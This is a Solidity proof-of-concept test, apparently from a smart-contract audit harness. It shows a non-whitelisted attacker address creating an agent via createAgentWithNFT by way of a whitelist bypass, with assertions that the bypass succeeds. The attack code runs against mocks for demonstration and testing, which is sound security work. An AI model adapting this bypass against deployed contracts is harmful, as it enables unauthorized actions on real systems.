// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L11_r1 is ExhibitHarness {
    function _setupNFT(address attacker, uint256 tokenId) private returns (MockERC721 nft) {
        nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xB0B);
        uint256 tokenId = 1;

        _setupNFT(attacker, tokenId);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId,
            "",
            address(0),
            "",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "nft not marked pickup");
    }
}
